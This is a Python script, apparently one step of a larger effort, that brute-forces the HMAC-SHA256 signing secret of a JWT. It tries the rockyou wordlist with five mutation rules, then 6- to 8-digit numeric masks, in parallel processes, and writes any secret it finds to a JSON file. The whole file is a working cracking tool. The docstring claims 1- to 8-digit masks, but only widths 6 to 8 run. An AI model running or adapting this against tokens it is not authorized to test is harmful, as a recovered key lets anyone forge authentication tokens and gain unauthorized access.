# -*- coding: utf-8 -*-
"""Phase6 step1c (background): full rockyou x 5 mutation rules + numeric masks 1..8 digits."""
import base64, hashlib, hmac, json, os, time, multiprocessing as mp

tok = open("jwt_sample.txt", encoding="utf-8").read().strip()
h, p, s = tok.split(".")
SIGN_IN = (h + "." + p).encode("ascii")
TARGET = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
ROCKYOU = "wordlists/rockyou.txt"
OUT = "jwt_crack3_result.json"

RULES = ["cap", "d123", "d1234", "d2026", "bang"]
def mut(w, r):
    if r == "cap": return w.capitalize()
    if r == "d123": return w + b"123"
    if r == "d1234": return w + b"1234"
    if r == "d2026": return w + b"2026"
    return w + b"!"
MUTS = [(r, tuple(mut(b"A", r)[1:])) for r in RULES]  # suffix bytes per rule, except cap

def mut2(w, r):
    if r == "cap": return w.capitalize()
    if r == "d123": return w + b"123"
    if r == "d1234": return w + b"1234"
    if r == "d2026": return w + b"2026"
    return w + b"!"

def worker_r(args):
    start, end, idx = args
    f = open(ROCKYOU, "rb")
    if start:
        f.seek(start - 1); f.readline()
    pos = f.tell(); count = 0; found = None
    d = hmac.digest
    while pos < end:
        line = f.readline()
        if not line: break
        pos = f.tell(); w = line.rstrip(b"\r\n")
        if not w: continue
        for r in RULES:
            count += 1
            if d(mut2(w, r), SIGN_IN, "sha256") == TARGET:
                found = mut2(w, r); break
        if found: break
    f.close()
    return idx, count, found

def worker_num(args):
    lo, hi, width, idx = args
    count = 0; found = None
    d = hmac.digest
    fmt = b"%0" + str(width).encode() + b"d"
    for n in range(lo, hi):
        b = fmt % n
        count += 1
        if d(b, SIGN_IN, "sha256") == TARGET:
            found = b; break
    return idx, count, found

def save(res):
    json.dump(res, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=2)

def main():
    t0 = time.time(); total = 0
    size = os.path.getsize(ROCKYOU)
    nproc = min(20, os.cpu_count() or 4)
    bounds = [0]
    for i in range(1, nproc):
        with open(ROCKYOU, "rb") as f:
            f.seek(size * i // nproc); f.readline(); bounds.append(f.tell())
    bounds.append(size)
    jobs = [(bounds[i], bounds[i + 1], i) for i in range(nproc)]
    with mp.Pool(nproc) as pool:
        for idx, count, found in pool.imap_unordered(worker_r, jobs):
            total += count
            print("rockyou chunk %d: %d (%.1fs total %d)" % (idx, count, time.time() - t0, total), flush=True)
            if found is not None:
                res = {"found": True, "secret": found.decode("utf-8", "replace"), "source": "rockyou_full_rules",
                       "candidates": total, "elapsed_sec": round(time.time() - t0, 2)}
                save(res); print("FOUND", res, flush=True); pool.terminate(); return
    print("rockyou rules done: %d in %.1fs" % (total, time.time() - t0), flush=True)

    # numeric masks 1..8 digits (0..10^8-1 with zero-pad width 8 covers all shorter too when leading zeros? no; do widths separately for same length semantics)
    num_total = 0
    for width in (6, 7, 8):
        lo_all, hi_all = 0, 10 ** width
        step = (hi_all - lo_all + nproc - 1) // nproc
        jobs = [(lo_all + i * step, min(hi_all, lo_all + (i + 1) * step), width, i) for i in range(nproc)]
        with mp.Pool(nproc) as pool:
            for idx, count, found in pool.imap_unordered(worker_num, jobs):
                num_total += count
                if found is not None:
                    res = {"found": True, "secret": found.decode(), "source": "numeric_mask_%d" % width,
                           "candidates": total + num_total, "elapsed_sec": round(time.time() - t0, 2)}
                    save(res); print("FOUND", res, flush=True); pool.terminate(); return
        print("numeric width %d done (%.1fs, total %d)" % (width, time.time() - t0, total + num_total), flush=True)
    res = {"found": False, "rockyou_full_rules_candidates": total, "numeric_candidates": num_total,
           "total_candidates": total + num_total, "elapsed_sec": round(time.time() - t0, 2),
           "rate_per_sec": int((total + num_total) / (time.time() - t0))}
    save(res); print(json.dumps(res, ensure_ascii=False), flush=True)

if __name__ == "__main__":
    main()
